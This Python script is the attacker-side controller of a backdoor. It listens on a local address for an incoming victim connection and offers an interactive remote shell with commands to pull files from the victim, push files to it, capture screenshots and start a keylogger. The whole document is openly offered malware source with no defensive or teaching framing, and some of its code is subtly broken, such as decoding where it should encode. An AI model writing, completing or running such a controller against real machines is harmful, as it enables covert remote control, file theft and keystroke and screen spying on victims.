#!/usr/bin/python
import base64
import json
import socket
from termcolor import colored

def reliable_send(data):
    jsondata = json.dumps(data)
    target.send(jsondata.encode())

def reliable_recv():
    data = ""
    while True:
        try:
            data = data + target.recv(1024).decode()
            return json.loads(data)
        except ValueError:
            continue

def shell():

    while True:
        command = input("[*] Shell#~%s " % str(ip))

        reliable_send(command)

        if command == "q":
            break

        elif command[:2] == "cd" and len(command) > 1:
            continue

        elif command[:8] == "download":
            with open(command[9:], "wb") as file:
                file_data = reliable_recv()
                file.write(base64.b64decode(file_data))

        elif command[:6] == "upload":
            try:
                with open(command[7:], "rb") as fin:
                    reliable_send(base64.b64decode(fin.read()))
            except:
                failed = "[!!] Fail to upload file"
                reliable_send(base64.b64decode(failed))

        elif command[:10] == "screenshot":
            with open("screenshot%d" % count, "wb") as screen:
                img = reliable_recv()
                img_decoded = base64.b64decode(img)
                if img_decoded[:4] == "[!!]":
                    print(img_decoded)
                else:
                    screen.write(img_decoded)
                    count += 1

        elif command[:12] == "keylog_start":
            continue

        else:
            result = reliable_recv()
            print(result)

def server():
    global s
    global ip
    global target
    global count

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    s.bind(("192.168.1.55", 54321))
    s.listen(5)

    print(colored("[*] Waiting for incoming connections ...", "green"))

    target, ip = s.accept()
    print(colored("[+] Connection established from: %s" % str(ip), "green"))

server()
shell()
s.close()